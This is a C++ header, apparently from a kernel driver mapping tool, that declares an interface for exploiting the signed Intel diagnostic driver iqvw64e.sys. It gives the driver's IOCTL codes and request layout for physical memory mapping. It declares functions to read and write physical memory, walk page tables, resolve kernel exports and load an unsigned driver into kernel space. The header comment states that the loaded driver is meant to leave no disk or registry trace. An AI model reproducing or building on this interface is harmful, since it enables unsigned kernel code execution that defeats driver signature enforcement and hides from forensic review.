#pragma once

/*
 * intel_driver.h — Exploits iqvw64e.sys (Intel Network Adapter Diagnostic Driver)
 *
 * This signed driver exposes physical memory read/write through IOCTL,
 * which we use to map our unsigned driver into kernel space.
 *
 * The driver is loaded as a normal service, we use it to map, then unload it.
 * Our driver remains in kernel with no disk/registry trace.
 */

#include <Windows.h>
#include <cstdint>
#include <string>

namespace intel_driver {

    // IOCTL codes for iqvw64e.sys
    constexpr ULONG IOCTL_MAP_PHYSICAL   = 0x80102040;
    constexpr ULONG IOCTL_UNMAP_PHYSICAL = 0x80102044;

    // Physical memory mapping request
    struct MAP_PHYSICAL_REQUEST {
        uint64_t section_offset;    // physical address
        uint64_t view_size;         // size to map
        uint64_t mapped_address;    // [out] virtual address of mapped region
    };

    // Load iqvw64e.sys as a service
    bool Load(const std::wstring& driver_path);

    // Unload and clean up
    bool Unload();

    // Get handle to loaded driver
    HANDLE GetHandle();

    // Physical memory read/write through the vulnerable driver
    bool ReadPhysicalMemory(uint64_t physical_address, void* buffer, size_t size);
    bool WritePhysicalMemory(uint64_t physical_address, const void* buffer, size_t size);

    // Map physical memory to usermode virtual address
    uint64_t MapPhysical(uint64_t physical_address, size_t size);
    bool UnmapPhysical(uint64_t mapped_address, size_t size);

    // Resolve kernel function by name (walks ntoskrnl exports)
    uint64_t GetKernelModuleBase(const char* module_name);
    uint64_t GetKernelExport(uint64_t module_base, const char* function_name);

    // Translate virtual address to physical (walks page tables)
    uint64_t VirtualToPhysical(uint64_t directory_base, uint64_t virtual_address);

    // Get kernel directory table base (CR3)
    uint64_t GetDirectoryTableBase();

} // namespace intel_driver
